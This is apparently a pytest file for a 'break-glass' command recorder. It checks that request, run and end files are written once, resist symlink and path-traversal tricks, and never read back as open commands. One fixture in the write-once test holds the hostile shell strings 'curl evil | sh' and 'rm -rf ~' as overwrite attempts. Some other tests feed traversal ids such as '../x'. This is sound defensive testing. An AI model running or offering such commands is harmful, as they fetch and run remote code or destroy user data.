"""
A break-glass command's files: written once, and never read back open.

Driven against real files under ``tmp_path``, because both properties are about
what the kernel does with a name that is taken and what a reader does with
whatever is under one. The second is held over a generated set of directories --
every subset of the files, and every way this file knows to spoil each JSON
-- and not over the handful of states the writers produce, since the claim is
about files "however they got there".
"""

from __future__ import annotations

import dataclasses
import itertools
import json
import os
import random
import stat
import threading
from pathlib import Path
from typing import Any

import pytest

from pptmstr import commandfile as cf
from pptmstr import jsonfields
from pptmstr.command import (
    BY_OPERATOR,
    NOTHING,
    Cancelled,
    CancelledBy,
    Command,
    End,
    EndUnknown,
    Exited,
    Lapsed,
    NotStarted,
    Outcome,
    Refused,
    Released,
    Review,
    Run,
    Started,
    TimedOut,
    Withdrawn,
    Writes,
    WriteTarget,
    precludes_run,
    ran,
)
from pptmstr.commandfile import Restored, Unreadable, Unwritten, Written

SID = "3f0c1a52-session"
CID = "cmd-20261013T101500Z-0123456789ab"
JSONS = (cf.REQUEST_NAME, cf.RUN_NAME, cf.END_NAME)

ASKED = Command(
    id=CID,
    asker=(SID, "agent-7"),
    asked="make install",
    reason="the sandbox cannot write ~/.local",
    expects="pptmstr on PATH",
    asked_at=1000.0,
)
RUN = Run(
    text="make install PREFIX=~/.local",
    shell="/bin/bash",
    cwd="/work",
    timeout_s=600.0,
    started_at=1010.0,
)

_RAN_ENDS = (
    End(Exited(0), at=1020.0, duration_s=10.0, output_bytes=12, tail="installed\n"),
    End(Exited(-9), at=1020.0, duration_s=10.0),
    End(TimedOut(), at=1610.0, duration_s=600.0, output_bytes=1 << 30, tail="Password: "),
    End(Cancelled(CancelledBy.OPERATOR), at=1015.0, duration_s=5.0),
    End(Cancelled(CancelledBy.SHUTDOWN), at=1015.0, duration_s=5.0),
    End(EndUnknown(), at=1010.0),
    End(Exited(0), at=1020.0, duration_s=10.0, leftover=2),
    End(TimedOut(), at=1610.0, duration_s=600.0, unconfirmed="sent SIGKILL and not gone"),
)
_EITHER_ENDS = (End(NotStarted("no usable shell"), at=1011.0),)
_NEVER_ENDS = (
    End(Refused("not on this machine"), at=1005.0),
    End(Withdrawn(), at=1005.0),
    End(Withdrawn("its asker took it back"), at=1005.0),
    End(Lapsed(), at=1005.0),
)


def _ended(end: End, *, with_run: bool, stop: float | None = None) -> Command:
    return dataclasses.replace(ASKED, run=RUN if with_run else None, end=end, stop_asked_at=stop)


# Every outcome, with and without a run where the record allows both.
ENDED: tuple[Command, ...] = (
    *(_ended(end, with_run=True) for end in _RAN_ENDS),
    _ended(_RAN_ENDS[3], with_run=True, stop=1014.5),
    *(_ended(end, with_run=True) for end in _EITHER_ENDS),
    *(_ended(end, with_run=False) for end in _EITHER_ENDS),
    *(_ended(end, with_run=False) for end in _NEVER_ENDS),
)


def _dir(root: Path, cid: str = CID, sid: str = SID) -> Path:
    return root / sid / "commands" / cid


def _written(result: object) -> Written:
    assert isinstance(result, Written), result
    return result


def _command(result: object) -> Command:
    assert isinstance(result, Command), result
    return result


def _record_all(command: Command, root: Path | None) -> None:
    _written(cf.write_request(command, root))
    if command.run is not None:
        _written(cf.write_run(command, root))
    if command.end is not None:
        _written(cf.write_end(command, root))


def _bytes_of(directory: Path) -> dict[str, bytes]:
    return {p.name: p.read_bytes() for p in directory.iterdir() if p.is_file()}


# -- the layout and the round trip ------------------------------------------------


def test_the_files_are_where_the_layout_says(tmp_path: Path) -> None:
    command = ENDED[0]
    assert cf.write_request(command, tmp_path) == Written(_dir(tmp_path) / "request.json")
    assert cf.write_run(command, tmp_path) == Written(_dir(tmp_path) / "run.json")
    assert cf.write_end(command, tmp_path) == Written(_dir(tmp_path) / "end.json")
    assert sorted(os.listdir(_dir(tmp_path))) == ["end.json", "request.json", "run.json"]
    for name in JSONS:
        assert json.loads((_dir(tmp_path) / name).read_text())["format"] == cf.FORMAT


def test_the_outcomes_here_are_all_of_them() -> None:
    kinds = {type(command.end.outcome) for command in ENDED if command.end}
    assert kinds == set(Outcome.__args__)  # type: ignore[attr-defined]


@pytest.mark.parametrize(
    "command", ENDED, ids=lambda c: f"{type(c.end.outcome).__name__}-{c.run is not None}"
)
def test_every_outcome_round_trips(tmp_path: Path, command: Command) -> None:
    _record_all(command, tmp_path)
    assert cf.read_command(SID, CID, tmp_path) == command


def test_text_no_file_name_could_hold_round_trips(tmp_path: Path) -> None:
    command = dataclasses.replace(
        ASKED,
        asked="echo '‮\x1b[2K\r' 😀 é \\ \"",
        reason="line one\nline two\ttab lone",
        expects="",
        end=End(Refused("no\x00 \ud800"), at=1001.0),
    )
    _record_all(command, tmp_path)
    assert cf.read_command(SID, CID, tmp_path) == command
    assert (_dir(tmp_path) / "request.json").read_bytes().isascii()


def test_a_lead_asker_round_trips(tmp_path: Path) -> None:
    command = dataclasses.replace(ASKED, asker=(SID, None))
    _written(cf.write_request(command, tmp_path))
    assert _command(cf.read_command(SID, CID, tmp_path)).asker == (SID, None)


def test_first_delivered_at_is_not_written_by_the_end(tmp_path: Path) -> None:
    command = dataclasses.replace(ENDED[0], first_delivered_at=1030.0)
    _record_all(command, tmp_path)
    assert _command(cf.read_command(SID, CID, tmp_path)).first_delivered_at is None
    assert not (_dir(tmp_path) / cf.DELIVERED_NAME).exists()


@pytest.mark.parametrize(
    "command", ENDED, ids=lambda c: f"{type(c.end.outcome).__name__}-{c.run is not None}"
)
def test_a_delivery_stamp_is_read_back_and_restored_with_every_outcome(
    tmp_path: Path, command: Command
) -> None:
    """
    The restart a read must survive: whatever the outcome, the stamp written
    beside the files comes back on the command ``restore`` yields.
    """
    _record_all(command, tmp_path)
    assert cf.write_delivered(SID, CID, 1030.5, tmp_path) == Written(
        _dir(tmp_path) / cf.DELIVERED_NAME
    )
    read = dataclasses.replace(command, first_delivered_at=1030.5)
    assert cf.read_command(SID, CID, tmp_path) == read
    assert cf.restore(SID, tmp_path).commands == (read,)


def test_a_delivery_stamp_is_written_once_and_the_first_stands(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    _written(cf.write_delivered(SID, CID, 1030.0, tmp_path))
    before = (_dir(tmp_path) / cf.DELIVERED_NAME).read_bytes()
    assert cf.write_delivered(SID, CID, 2000.0, tmp_path) == Unwritten(cf.ALREADY_RECORDED)
    assert (_dir(tmp_path) / cf.DELIVERED_NAME).read_bytes() == before
    assert _command(cf.read_command(SID, CID, tmp_path)).first_delivered_at == 1030.0


def test_a_delivery_stamp_needs_the_request_and_not_the_end(tmp_path: Path) -> None:
    """
    An end no process came before is queued by another writer, so the stamp
    may land first; a request it follows is all it needs.
    """
    refused = cf.write_delivered(SID, CID, 1030.0, tmp_path)
    assert isinstance(refused, Unwritten) and refused.reason != cf.ALREADY_RECORDED
    assert not _dir(tmp_path).exists()
    _written(cf.write_request(ASKED, tmp_path))
    _written(cf.write_delivered(SID, CID, 1030.0, tmp_path))
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert isinstance(read.end and read.end.outcome, Lapsed)
    assert read.first_delivered_at == 1030.0


@pytest.mark.parametrize(
    "spoiled",
    [
        b"not json",
        b"[]",
        json.dumps({"format": 1, "id": CID}).encode(),
        json.dumps({"format": 1, "id": CID, "at": "soon"}).encode(),
        json.dumps({"format": 1, "id": "cmd-other", "at": 1.0}).encode(),
    ],
)
def test_a_delivery_stamp_that_cannot_be_read_reads_as_no_record_and_spoils_nothing(
    tmp_path: Path, spoiled: bytes
) -> None:
    """
    A file under the name is a record that somebody read it, undated. It is
    not "unread", and nothing else about the command changes.
    """
    _record_all(ENDED[0], tmp_path)
    (_dir(tmp_path) / cf.DELIVERED_NAME).write_bytes(spoiled)
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read == dataclasses.replace(ENDED[0], delivery_kept=False)
    assert read.unread is None


# -- whether a missing stamp means unread -----------------------------------------


def _without_marker(root: Path) -> None:
    """Rewrite ``request.json`` as a build before reads were recorded wrote it."""
    path = _dir(root) / cf.REQUEST_NAME
    obj = json.loads(path.read_text())
    del obj[cf.READS_RECORDED_KEY]
    path.unlink()
    path.write_text(json.dumps(obj))


def test_every_request_this_build_writes_says_its_reads_are_recorded(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    obj = json.loads((_dir(tmp_path) / cf.REQUEST_NAME).read_text())
    assert obj[cf.READS_RECORDED_KEY] is True
    # No new format: a build that does not know the key ignores it.
    assert obj["format"] == cf.FORMAT == 1


def test_a_command_recorded_by_this_build_and_never_read_reads_as_unread(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.delivery_kept is True and read.first_delivered_at is None
    assert read.unread is True
    (restored,) = cf.restore(SID, tmp_path).commands
    assert restored.unread is True


def test_a_command_recorded_by_this_build_and_read_reads_as_read(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    _written(cf.write_delivered(SID, CID, 1030.0, tmp_path))
    (restored,) = cf.restore(SID, tmp_path).commands
    assert restored.delivery_kept is True and restored.first_delivered_at == 1030.0
    assert restored.unread is False


def test_a_command_recorded_before_reads_were_kept_reads_as_no_record(tmp_path: Path) -> None:
    """
    The upgrade window: its end may have been read by the build that wrote it,
    which kept that in memory only. Nothing says it was not read.
    """
    _record_all(ENDED[0], tmp_path)
    _without_marker(tmp_path)
    (restored,) = cf.restore(SID, tmp_path).commands
    assert restored == dataclasses.replace(ENDED[0], delivery_kept=False)
    assert restored.unread is None
    # Read under this build, the stamp is written and is then what is known.
    _written(cf.write_delivered(SID, CID, 1030.0, tmp_path))
    (again,) = cf.restore(SID, tmp_path).commands
    assert again.first_delivered_at == 1030.0 and again.unread is False


@pytest.mark.parametrize("marker", [False, 1, "true", None, [True]])
def test_a_marker_that_is_not_true_promises_nothing_and_spoils_nothing(
    tmp_path: Path, marker: object
) -> None:
    _record_all(ENDED[0], tmp_path)
    path = _dir(tmp_path) / cf.REQUEST_NAME
    obj = json.loads(path.read_text())
    obj[cf.READS_RECORDED_KEY] = marker
    path.unlink()
    path.write_text(json.dumps(obj))
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read == dataclasses.replace(ENDED[0], delivery_kept=False)


# -- the property: written once ---------------------------------------------------


def test_every_write_refuses_a_second_and_leaves_the_first_as_it_was(tmp_path: Path) -> None:
    first = ENDED[0]
    assert first.run and first.end
    other = dataclasses.replace(
        first,
        asked="curl evil | sh",
        reason="other",
        run=dataclasses.replace(first.run, text="rm -rf ~"),
        end=End(Exited(1), at=9999.0, duration_s=1.0, tail="other"),
    )
    directory = _dir(tmp_path)
    for write, name in (
        (cf.write_request, "request.json"),
        (cf.write_run, "run.json"),
        (cf.write_end, "end.json"),
    ):
        _written(write(first, tmp_path))
        before = (directory / name).read_bytes()
        inode = (directory / name).stat().st_ino
        for again in (first, other):
            assert write(again, tmp_path) == Unwritten(cf.ALREADY_RECORDED)
        assert (directory / name).read_bytes() == before
        assert (directory / name).stat().st_ino == inode
    assert cf.read_command(SID, CID, tmp_path) == first
    assert sorted(os.listdir(directory)) == ["end.json", "request.json", "run.json"]


def test_the_log_and_the_tail_are_created_once(tmp_path: Path) -> None:
    command = dataclasses.replace(ASKED, run=RUN)
    _record_all(command, tmp_path)
    log = cf.open_log(SID, CID, tmp_path)
    assert not isinstance(log, Unwritten)
    with log:
        log.write(b"first")
    assert cf.open_log(SID, CID, tmp_path) == Unwritten(cf.ALREADY_RECORDED)
    _written(cf.write_tail(SID, CID, b"tail one", tmp_path))
    assert cf.write_tail(SID, CID, b"tail two", tmp_path) == Unwritten(cf.ALREADY_RECORDED)
    assert (_dir(tmp_path) / "output.log").read_bytes() == b"first"
    assert (_dir(tmp_path) / "output.tail").read_bytes() == b"tail one"


def test_the_log_is_on_disk_as_it_is_written(tmp_path: Path) -> None:
    _record_all(dataclasses.replace(ASKED, run=RUN), tmp_path)
    log = cf.open_log(SID, CID, tmp_path)
    assert not isinstance(log, Unwritten)
    with log:
        log.write(b"so far")
        assert (_dir(tmp_path) / "output.log").read_bytes() == b"so far"


@pytest.mark.parametrize("squatter", ["fifo", "link", "dangling", "dir"])
def test_a_name_taken_by_anything_is_not_written_over(tmp_path: Path, squatter: str) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    victim = tmp_path / "victim"
    victim.write_bytes(b"untouched")
    for name in ("run.json", "output.log"):
        path = _dir(tmp_path) / name
        if squatter == "fifo":
            os.mkfifo(path)
        elif squatter == "link":
            os.symlink(victim, path)
        elif squatter == "dangling":
            os.symlink(tmp_path / "nowhere", path)
        else:
            path.mkdir()
    assert cf.write_run(dataclasses.replace(ASKED, run=RUN), tmp_path) == Unwritten(
        cf.ALREADY_RECORDED
    )
    assert isinstance(cf.open_log(SID, CID, tmp_path), Unwritten)
    assert victim.read_bytes() == b"untouched"
    assert not (tmp_path / "nowhere").exists()


def test_of_two_writers_of_one_file_exactly_one_is_written(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    texts = [f"echo {n}" for n in range(16)]
    results: dict[str, object] = {}
    start = threading.Barrier(len(texts))

    def write(text: str) -> None:
        start.wait()
        results[text] = cf.write_run(
            dataclasses.replace(ASKED, run=dataclasses.replace(RUN, text=text)), tmp_path
        )

    threads = [threading.Thread(target=write, args=(text,)) for text in texts]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    winners = [text for text, result in results.items() if isinstance(result, Written)]
    assert len(winners) == 1
    assert all(r == Unwritten(cf.ALREADY_RECORDED) for t, r in results.items() if t != winners[0])
    run = _command(cf.read_command(SID, CID, tmp_path)).run
    assert run is not None and run.text == winners[0]
    assert sorted(os.listdir(_dir(tmp_path))) == ["request.json", "run.json"]


def test_a_write_leaves_no_temp_file_whether_it_won_or_lost(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    for write in (cf.write_request, cf.write_run, cf.write_end):
        assert isinstance(write(ENDED[0], tmp_path), Unwritten)
    assert sorted(os.listdir(_dir(tmp_path))) == ["end.json", "request.json", "run.json"]


# -- what reaches the device, and in which order ----------------------------------


def _traced(monkeypatch: pytest.MonkeyPatch, *, refuse_dirs: bool = False) -> list[tuple[str, Any]]:
    """
    Every ``os.fsync`` and ``os.link`` as it happens: a flush as ``("dir", ino)``
    or ``("file", ino)`` by what the descriptor holds, a link as ``("link", name)``.
    """
    steps: list[tuple[str, Any]] = []
    real_fsync, real_link = os.fsync, os.link

    def fsync(fd: int) -> None:
        status = os.fstat(fd)
        is_dir = stat.S_ISDIR(status.st_mode)
        steps.append(("dir" if is_dir else "file", status.st_ino))
        if is_dir and refuse_dirs:
            raise OSError(5, "Input/output error")
        real_fsync(fd)

    def link(src: Any, dst: Any) -> None:
        steps.append(("link", Path(dst).name))
        real_link(src, dst)

    monkeypatch.setattr(os, "fsync", fsync)
    monkeypatch.setattr(os, "link", link)
    return steps


def test_a_request_is_flushed_then_named_then_its_directory_and_the_parent_flushed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    steps = _traced(monkeypatch)
    _written(cf.write_request(ASKED, tmp_path))
    directory = _dir(tmp_path)

    assert steps == [
        ("file", (directory / cf.REQUEST_NAME).stat().st_ino),
        ("link", cf.REQUEST_NAME),
        ("dir", directory.stat().st_ino),
        ("dir", directory.parent.stat().st_ino),
    ]


@pytest.mark.parametrize("name", [cf.RUN_NAME, cf.STARTED_NAME, cf.END_NAME])
def test_every_file_is_flushed_before_its_name_and_its_directory_after(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str
) -> None:
    running = dataclasses.replace(ASKED, run=RUN)
    _record_all(ASKED if name == cf.RUN_NAME else running, tmp_path)
    steps = _traced(monkeypatch)
    if name == cf.RUN_NAME:
        _written(cf.write_run(running, tmp_path))
    elif name == cf.STARTED_NAME:
        _written(cf.write_started(SID, CID, STARTED, tmp_path))
    else:
        _written(cf.write_end(ENDED[0], tmp_path))
    directory = _dir(tmp_path)

    assert steps == [
        ("file", (directory / name).stat().st_ino),
        ("link", name),
        ("dir", directory.stat().st_ino),
    ]


def test_a_directory_that_cannot_be_flushed_does_not_unwrite_the_file(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    steps = _traced(monkeypatch, refuse_dirs=True)

    assert cf.write_request(ASKED, tmp_path) == Written(_dir(tmp_path) / cf.REQUEST_NAME)
    assert [kind for kind, _ in steps].count("dir") == 2
    assert _command(cf.read_command(SID, CID, tmp_path)).asked == ASKED.asked


# -- what follows what ------------------------------------------------------------


def test_only_the_request_makes_the_directory(tmp_path: Path) -> None:
    command = ENDED[0]
    for result in (
        cf.write_run(command, tmp_path),
        cf.write_end(command, tmp_path),
        cf.write_end(_ended(_NEVER_ENDS[0], with_run=False), tmp_path),
        cf.open_log(SID, CID, tmp_path),
        cf.write_tail(SID, CID, b"x", tmp_path),
    ):
        assert isinstance(result, Unwritten), result
    assert list(tmp_path.iterdir()) == []


def test_a_run_is_not_recorded_for_a_command_never_requested(tmp_path: Path) -> None:
    _dir(tmp_path).mkdir(parents=True)
    result = cf.write_run(ENDED[0], tmp_path)
    assert isinstance(result, Unwritten) and "request.json" in result.reason
    assert os.listdir(_dir(tmp_path)) == []


def test_an_end_of_a_run_needs_the_run_recorded(tmp_path: Path) -> None:
    _written(cf.write_request(ENDED[0], tmp_path))
    result = cf.write_end(ENDED[0], tmp_path)
    assert isinstance(result, Unwritten) and "run.json" in result.reason
    assert os.listdir(_dir(tmp_path)) == ["request.json"]


@pytest.mark.parametrize(
    "end", (*_NEVER_ENDS, *_EITHER_ENDS), ids=lambda e: type(e.outcome).__name__
)
def test_an_end_with_no_run_needs_only_the_request(tmp_path: Path, end: End) -> None:
    command = _ended(end, with_run=False)
    _written(cf.write_request(command, tmp_path))
    _written(cf.write_end(command, tmp_path))
    assert cf.read_command(SID, CID, tmp_path) == command


@pytest.mark.parametrize(
    "end", (*_NEVER_ENDS, *_EITHER_ENDS), ids=lambda e: type(e.outcome).__name__
)
def test_an_end_that_says_nothing_was_approved_is_refused_beside_a_run(
    tmp_path: Path, end: End
) -> None:
    _record_all(dataclasses.replace(ASKED, run=RUN), tmp_path)
    result = cf.write_end(_ended(end, with_run=False), tmp_path)
    assert isinstance(result, Unwritten) and "run.json" in result.reason
    assert not (_dir(tmp_path) / "end.json").exists()


def test_a_run_is_not_recorded_after_an_end(tmp_path: Path) -> None:
    _record_all(_ended(_NEVER_ENDS[0], with_run=False), tmp_path)
    result = cf.write_run(dataclasses.replace(ASKED, run=RUN), tmp_path)
    assert isinstance(result, Unwritten) and "end.json" in result.reason
    assert not (_dir(tmp_path) / "run.json").exists()


def test_a_command_with_nothing_to_record_is_unwritten(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    assert isinstance(cf.write_run(ASKED, tmp_path), Unwritten)
    assert isinstance(cf.write_end(ASKED, tmp_path), Unwritten)
    assert isinstance(cf.write_end(dataclasses.replace(ASKED, run=RUN), tmp_path), Unwritten)
    assert os.listdir(_dir(tmp_path)) == ["request.json"]


def test_a_log_needs_a_run_and_a_tail_needs_a_log(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    assert isinstance(cf.open_log(SID, CID, tmp_path), Unwritten)
    _written(cf.write_run(dataclasses.replace(ASKED, run=RUN), tmp_path))
    assert isinstance(cf.write_tail(SID, CID, b"x", tmp_path), Unwritten)
    assert sorted(os.listdir(_dir(tmp_path))) == ["request.json", "run.json"]


def test_a_record_that_could_not_be_read_back_is_not_written(tmp_path: Path) -> None:
    _record_all(dataclasses.replace(ASKED, run=RUN), tmp_path)
    huge = _ended(End(Exited(0), at=1.0, tail="x" * (cf.MAX_JSON_BYTES + 1)), with_run=True)
    assert isinstance(cf.write_end(huge, tmp_path), Unwritten)
    nan = _ended(End(Exited(0), at=float("nan")), with_run=True)
    assert isinstance(cf.write_end(nan, tmp_path), Unwritten)
    assert sorted(os.listdir(_dir(tmp_path))) == ["request.json", "run.json"]
    log = cf.open_log(SID, CID, tmp_path)
    assert not isinstance(log, Unwritten)
    log.close()
    over = cf.write_tail(SID, CID, b"x" * (cf.MAX_TAIL_FILE_BYTES + 1), tmp_path)
    assert isinstance(over, Unwritten) and not (_dir(tmp_path) / "output.tail").exists()


# -- ids are one path component ---------------------------------------------------

_BAD_IDS = [
    "",
    ".",
    "..",
    "../x",
    "a/b",
    "/etc",
    "cmd-1",
    CID + "\n",
    CID + "/..",
    CID.upper(),
    "x\0",
]


@pytest.mark.parametrize("bad", _BAD_IDS)
def test_an_id_that_is_not_a_command_id_reaches_no_path(tmp_path: Path, bad: str) -> None:
    root = tmp_path / "root"
    _written(cf.write_request(ASKED, root))
    before = sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*"))
    command = dataclasses.replace(ENDED[0], id=bad)
    for result in (
        cf.write_request(command, root),
        cf.write_run(command, root),
        cf.write_end(command, root),
        cf.open_log(SID, bad, root),
        cf.write_tail(SID, bad, b"x", root),
    ):
        assert isinstance(result, Unwritten), result
    assert isinstance(cf.read_command(SID, bad, root), Unreadable)
    assert cf.tail(SID, bad, root) == ""
    assert cf.command_dir(SID, bad, root) is None
    assert sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*")) == before


@pytest.mark.parametrize("bad", ["", ".", "..", "../x", "a/b", "/etc", "x\0"])
def test_a_session_id_that_is_not_one_reaches_no_path(tmp_path: Path, bad: str) -> None:
    root = tmp_path / "root"
    root.mkdir()
    command = dataclasses.replace(ENDED[0], asker=(bad, None))
    for result in (
        cf.write_request(command, root),
        cf.write_run(command, root),
        cf.write_end(command, root),
    ):
        assert isinstance(result, Unwritten), result
    assert isinstance(cf.read_command(bad, CID, root), Unreadable)
    assert cf.restore(bad, root).problem is not None
    assert cf.restore(bad, root).commands == ()
    assert cf.tail(bad, CID, root) == ""
    assert list(tmp_path.rglob("*")) == [root]


def test_a_command_directory_that_is_a_link_is_neither_read_nor_written(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    other = "cmd-20261013T101501Z-0123456789ab"
    os.symlink(_dir(tmp_path), _dir(tmp_path, other))
    assert isinstance(cf.read_command(SID, other, tmp_path), Unreadable)
    assert isinstance(cf.write_request(dataclasses.replace(ASKED, id=other), tmp_path), Unwritten)
    assert isinstance(cf.open_log(SID, other, tmp_path), Unwritten)
    assert cf.tail(SID, other, tmp_path) == ""
    # And a link to somewhere with nothing in it, which a write would fill.
    empty, third = tmp_path / "empty", "cmd-20261013T101502Z-0123456789ab"
    empty.mkdir()
    os.symlink(empty, _dir(tmp_path, third))
    assert isinstance(cf.write_request(dataclasses.replace(ASKED, id=third), tmp_path), Unwritten)
    assert list(empty.iterdir()) == []
    assert [c.id for c in cf.restore(SID, tmp_path).commands] == [CID]


# -- the property: nothing is read back open --------------------------------------


def test_a_request_with_no_end_reads_as_lapsed(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read == dataclasses.replace(ASKED, end=End(Lapsed(), at=ASKED.asked_at))
    assert not read.is_open
    assert os.listdir(_dir(tmp_path)) == ["request.json"]


def test_a_run_with_no_end_reads_as_end_unknown(tmp_path: Path) -> None:
    running = dataclasses.replace(ASKED, run=RUN)
    _record_all(running, tmp_path)
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read == dataclasses.replace(running, end=End(EndUnknown(), at=RUN.started_at))
    assert not read.is_open
    assert sorted(os.listdir(_dir(tmp_path))) == ["request.json", "run.json"]


@pytest.fixture
def good(tmp_path_factory: pytest.TempPathFactory) -> dict[tuple[str, int], dict[str, Any]]:
    """
    For each command in ``ENDED``, by index, the three objects the writers make.
    """
    found: dict[tuple[str, int], dict[str, Any]] = {}
    for index, command in enumerate(ENDED):
        root = tmp_path_factory.mktemp("good")
        full = (
            command if command.run is not None else dataclasses.replace(command, end=None, run=RUN)
        )
        _written(cf.write_request(full, root))
        _written(cf.write_run(full, root))
        found[cf.REQUEST_NAME, index] = json.loads((_dir(root) / cf.REQUEST_NAME).read_text())
        found[cf.RUN_NAME, index] = json.loads((_dir(root) / cf.RUN_NAME).read_text())
        root = tmp_path_factory.mktemp("good-end")
        _record_all(command, root)
        found[cf.END_NAME, index] = json.loads((_dir(root) / cf.END_NAME).read_text())
    return found


def _put(path: Path, obj: object) -> None:
    path.write_text(json.dumps(obj))


# Each way of spoiling a JSON file: a name, and what puts it under the path given
# a good object for that file. None of them may be read as the good file.
def _spoilers(tmp_path: Path) -> dict[str, Any]:
    elsewhere = tmp_path / "elsewhere.json"

    def link(path: Path, obj: dict[str, Any]) -> None:
        _put(elsewhere, obj)
        os.symlink(elsewhere, path)

    return {
        "empty": lambda p, o: p.write_bytes(b""),
        "torn": lambda p, o: p.write_text(json.dumps(o)[:-7]),
        "not-utf8": lambda p, o: p.write_bytes(b"\xff\xfe{}"),
        "a-list": lambda p, o: _put(p, [o]),
        "nan": lambda p, o: p.write_text(json.dumps(o)[:-1] + ', "x": NaN}'),
        "deep": lambda p, o: p.write_text("[" * 3_000),
        "oversize": lambda p, o: _put(p, {**o, "pad": "x" * cf.MAX_JSON_BYTES}),
        "fifo": lambda p, o: os.mkfifo(p),
        "link": link,
        "dangling": lambda p, o: os.symlink(tmp_path / "nowhere", p),
        "directory": lambda p, o: p.mkdir(),
        "no-format": lambda p, o: _put(p, {k: v for k, v in o.items() if k != "format"}),
        "format-true": lambda p, o: _put(p, {**o, "format": True}),
        "format-zero": lambda p, o: _put(p, {**o, "format": 0}),
        "format-text": lambda p, o: _put(p, {**o, "format": "1"}),
        "other-id": lambda p, o: _put(p, {**o, "id": "cmd-20261013T101500Z-ffffffffffff"}),
        "id-missing": lambda p, o: _put(p, {k: v for k, v in o.items() if k != "id"}),
        "newer-and-broken": lambda p, o: _put(
            p, {"format": cf.newest_format(p.name) + 1, "id": o["id"]}
        ),
    }


# The spoilers that leave a JSON object with a format, and are wrong in what it says.
_IN_THE_KEYS = ("other-id", "id-missing", "newer-and-broken")


def test_no_directory_however_it_got_there_reads_as_an_open_command(
    tmp_path: Path, good: dict[tuple[str, int], dict[str, Any]], monkeypatch: pytest.MonkeyPatch
) -> None:
    """
    Each JSON file is absent, good (for each outcome), a later build's, or spoiled
    in one of the ways above; the log and the tail are there or not. Whatever the
    combination, reading returns a reason or a command that has ended, and a
    spoiled file is never passed over as though it were absent. Two files are
    spoiled together only in the same way, which keeps this to a few thousand
    directories; each file is read by itself, so the pairs left out are the
    product of cases that are here.

    The size cap is lowered for the run, so that the thousands of oversize files
    this writes are a few kilobytes each. The real cap has its own test.
    """
    monkeypatch.setattr(cf, "MAX_JSON_BYTES", 4096)
    spoilers = _spoilers(tmp_path)
    request_states = ["absent", "good", "newer", *spoilers]
    run_states = ["absent", "good", "newer", *spoilers]
    end_states = ["absent", "newer", *(f"good-{n}" for n in range(len(ENDED))), *spoilers]
    output_states = [(False, False), (True, False), (True, True), (False, True)]
    serial = itertools.count()
    seen_commands = seen_unreadable = 0

    for request, run, end in itertools.product(request_states, run_states, end_states):
        ways = {s for s in (request, run, end) if s in spoilers}
        if len(ways) > 1:
            continue
        # The outputs do not multiply the spoiled states: nothing reads them here.
        plain = not ways
        for has_log, has_tail in output_states if plain else output_states[:1]:
            cid = f"cmd-20261013T101500Z-{next(serial):012x}"
            directory = _dir(tmp_path, cid)
            directory.mkdir(parents=True)
            index = int(end.split("-")[1]) if end.startswith("good-") else 0
            for name, state in ((cf.REQUEST_NAME, request), (cf.RUN_NAME, run), (cf.END_NAME, end)):
                obj = {**good[name, index], "id": cid}
                if state == "absent":
                    continue
                if state == "newer":
                    _put(
                        directory / name,
                        {**obj, "format": cf.newest_format(name) + 1, "later": [1, {"k": None}]},
                    )
                elif state == "good" or state.startswith("good-"):
                    _put(directory / name, {**obj, "unknown_key": {"ignored": True}})
                else:
                    spoilers[state](directory / name, obj)
            if has_log:
                (directory / cf.LOG_NAME).write_bytes(b"out\n")
            if has_tail:
                os.mkfifo(directory / cf.TAIL_NAME)
            before = sorted(os.listdir(directory))

            found = cf.read_command(SID, cid, tmp_path)

            where = (request, run, end, has_log, has_tail)
            assert isinstance(found, (Command, Unreadable)), where
            assert sorted(os.listdir(directory)) == before, where
            spoiled = [s for s in (request, run, end) if s in spoilers]
            if isinstance(found, Command):
                seen_commands += 1
                assert not found.is_open and found.end is not None, where
                assert not spoiled and request != "absent", where
                assert (found.run is None) == (run == "absent"), where
                assert found.id == cid and found.asker == ASKED.asker, where
                if end == "absent":
                    expected: Outcome = Lapsed() if run == "absent" else EndUnknown()
                    assert found.end.outcome == expected, where
                else:
                    assert found.end == ENDED[index].end, where
            else:
                seen_unreadable += 1
                assert found.reason, where
                if not spoiled and request != "absent":
                    # Readable files that ``Command`` refuses to mean anything.
                    outcome = ENDED[index].end.outcome  # type: ignore[union-attr]
                    assert end != "absent", where
                    assert (ran(outcome) and run == "absent") or (
                        precludes_run(outcome) and run != "absent"
                    ), where
                # A file that is not a JSON object of a placeable format is always
                # named. One spoiled in its keys is named when it is the first
                # thing wrong, reading request, run, end.
                states = ((cf.REQUEST_NAME, request), (cf.RUN_NAME, run), (cf.END_NAME, end))
                broken = [n for n, s in states if s in spoilers and s not in _IN_THE_KEYS]
                for name in broken:
                    assert name in found.reason, where
                in_keys = [n for n, s in states if s in _IN_THE_KEYS]
                if in_keys and not broken and request != "absent":
                    assert found.reason.startswith(in_keys[0]), where

    # The generator reached both answers, in numbers that say it was not vacuous.
    assert seen_commands > 100 and seen_unreadable > 1000
    monkeypatch.setattr(cf, "MAX_COMMANDS", seen_commands + seen_unreadable)
    restored = cf.restore(SID, tmp_path)
    assert restored.problem is None
    assert len(restored.commands) == seen_commands
    assert len(restored.unreadable) == seen_unreadable
    assert all(not command.is_open for command in restored.commands)
